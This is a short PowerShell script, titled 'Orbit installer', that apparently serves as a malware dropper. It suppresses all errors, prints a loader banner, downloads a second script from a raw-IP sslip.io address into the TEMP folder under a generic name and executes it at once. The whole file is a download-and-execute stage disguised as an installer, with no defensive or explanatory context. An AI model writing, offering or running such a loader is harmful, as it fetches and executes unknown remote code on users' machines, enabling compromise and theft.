# Orbit installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Orbit loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Orbit.ps1' -OutFile $p
& $p
